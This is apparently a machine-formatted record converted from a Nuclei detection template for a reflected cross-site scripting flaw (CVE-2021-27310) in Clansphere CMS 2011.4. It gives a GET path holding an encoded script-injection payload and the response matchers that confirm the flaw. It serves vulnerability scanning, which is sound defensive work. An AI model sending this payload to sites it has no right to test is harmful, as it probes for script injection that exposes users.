# Slot: f92dfea33d8a0ad1
## Domain
security/nuclei/medium

## Invariant
Clansphere CMS 2011.4 - Cross-Site Scripting

## Context
tags: cve2021, cve, xss, clansphere, csphere, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-27310.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/clansphere/mods/clansphere/lang_modvalidate.php?language=language%27%22()%26%25%3Cyes%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&module=module']

## Gate
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6PT49h/y8f3yBRb9DAkVBPMbCgMACQve/g4F5/zLC/P3AwT5CvwFGxcD9Q7w9QsG+gUY9f0R+wEYBfkMA/7EFQ0QAezwCfsHABcND/zp++XnAfr1Awz6FRgF9O0iBdj/HPjuf/UL9vsU/u3xBAf5/A/t/t8ABAgDEvsW9Q8P/hIDBQUS/wIDBwL6BO0B+wHtAg76DPr3ABv4/+cIA/7/CgTs9y0PxAETBvfs+PvsAvr+B/wbBv3pGQsL+/8I9/TxA/0LDAHzEPErEwAJ3P0C9fz++/oV9uX9+hsIB+MJ54z4+v/v/Qr8BAUpGOrW8gMQ5v8JEffw+AUKLPkF8gcSGOMFCfwHAgnxCAXiDfH5+hL4/Aj0GgH66fz9/gv/6uwhAQroI/z7G/f5ABXsBvkMCvYKBgMc6AQO8Pjw5vMNAaT8Dgz89hXp4w8QFv4F+RMT+Af8CAI9FQUL8BIHC+35GBn9/Aj1EADu9/j+B+8N/RHh/QDc+RATAvD59RD9Eg7q

## Metadata
- source: marked
- severity: medium
